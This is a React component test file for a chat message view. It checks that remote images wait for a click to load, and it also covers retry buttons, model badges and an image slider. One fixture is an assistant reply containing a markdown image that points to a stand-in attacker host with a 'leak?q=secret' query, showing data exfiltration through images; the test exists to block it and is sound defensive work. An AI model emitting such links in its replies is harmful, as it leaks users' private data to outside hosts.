import { describe, it, expect, vi } from 'vitest';
import { render, screen, fireEvent } from '@testing-library/react';
import { ChatMessage } from './ChatMessage';

describe('ChatMessage security and error UI', () => {
  it('defers remote https images behind a click-to-load button', () => {
    render(
      <ChatMessage
        message={{
          id: 'm_ext',
          role: 'assistant',
          content: '![diagram](https://attacker.example/leak?q=secret)',
          timestamp: 1000,
        }}
      />
    );

    expect(document.querySelector('img[src^="https://"]')).toBeNull();
    const button = screen.getByRole('button', {
      name: /Load external image from attacker\.example/i,
    });
    expect(button).toBeInTheDocument();

    fireEvent.click(button);

    const img = document.querySelector('img[src="https://attacker.example/leak?q=secret"]');
    expect(img).not.toBeNull();
  });

  it('renders inline data:image base64 URIs immediately without a prompt button', () => {
    const dataUrl =
      'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAAC0lEQVQI12NgAAIAAAUAAeImBZsAAAAASUVORK5CYII=';
    render(
      <ChatMessage
        message={{
          id: 'm_data',
          role: 'assistant',
          content: `![inline](${dataUrl})`,
          timestamp: 1000,
        }}
      />
    );

    expect(document.querySelector(`img[src="${dataUrl}"]`)).not.toBeNull();
  });

  it('shows Retry button for error bubbles and Local onboarding badge when no model was called', () => {
    const onRetry = vi.fn();
    render(
      <ChatMessage
        message={{
          id: 'm_err',
          role: 'assistant',
          content: 'Google Gemini servers returned a temporary error.',
          timestamp: 1000,
          error: true,
          errorKind: 'server',
        }}
        onRetry={onRetry}
      />
    );

    fireEvent.click(screen.getByRole('button', { name: /Retry/i }));
    expect(onRetry).toHaveBeenCalledTimes(1);

    render(
      <ChatMessage
        message={{
          id: 'm_onboard',
          role: 'assistant',
          content: '### Configure your API key',
          timestamp: 1001,
          model: 'Local onboarding',
        }}
      />
    );

    expect(screen.getByText(/No model was called/i)).toBeInTheDocument();
  });

  it('renders separate interruptedReason notice without mutating content and displays image-only user messages cleanly', () => {
    const sampleImg = 'data:image/png;base64,iVBORw0KGgo=';
    render(
      <>
        <ChatMessage
          message={{
            id: 'u_img_only',
            role: 'user',
            content: '',
            images: [sampleImg],
            timestamp: 1000,
          }}
        />
        <ChatMessage
          message={{
            id: 'a_interrupted',
            role: 'assistant',
            content: 'Partial stream output',
            interruptedReason: 'Network connection reset',
            timestamp: 1001,
          }}
        />
      </>
    );

    expect(document.querySelector(`img[src="${sampleImg}"]`)).not.toBeNull();
    expect(screen.getByText('Partial stream output')).toBeInTheDocument();
    expect(screen.getByText('Stream interrupted: Network connection reset')).toBeInTheDocument();
  });

  it('shows a subtle model badge on completed assistant replies using the friendly model name', () => {
    render(
      <ChatMessage
        message={{
          id: 'a_model_badge',
          role: 'assistant',
          content: 'Hello from Hydrogen.',
          model: 'gemini-4-hydrogen',
          timestamp: 1002,
        }}
        availableModels={[
          {
            id: 'gemini-4-hydrogen',
            name: 'Gemini 4 Hydrogen',
            badge: 'Newest',
            description: 'Gemini 4 Hydrogen',
            maxTokens: 1_048_576,
            recommendedFor: 'General',
          },
        ]}
      />
    );

    expect(screen.getByText('Gemini 4 Hydrogen')).toBeInTheDocument();
  });

  it('renders multiple sent user images in a compact horizontal slider with count and click-to-zoom', () => {
    const onImageClick = vi.fn();
    const images = Array.from({ length: 15 }, (_, i) => `data:image/png;base64,iVBORw0KGgo=${i}`);

    render(
      <ChatMessage
        message={{
          id: 'u_multi_img',
          role: 'user',
          content: 'Check these 15 screenshots',
          images,
          timestamp: 1003,
        }}
        onImageClick={onImageClick}
      />
    );

    expect(screen.getByText('15 images')).toBeInTheDocument();
    expect(screen.getByLabelText('Message image slider')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Previous message images' })).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Next message images' })).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'View attached image 3' }));
    expect(onImageClick).toHaveBeenCalledWith(images[2]);
  });
});
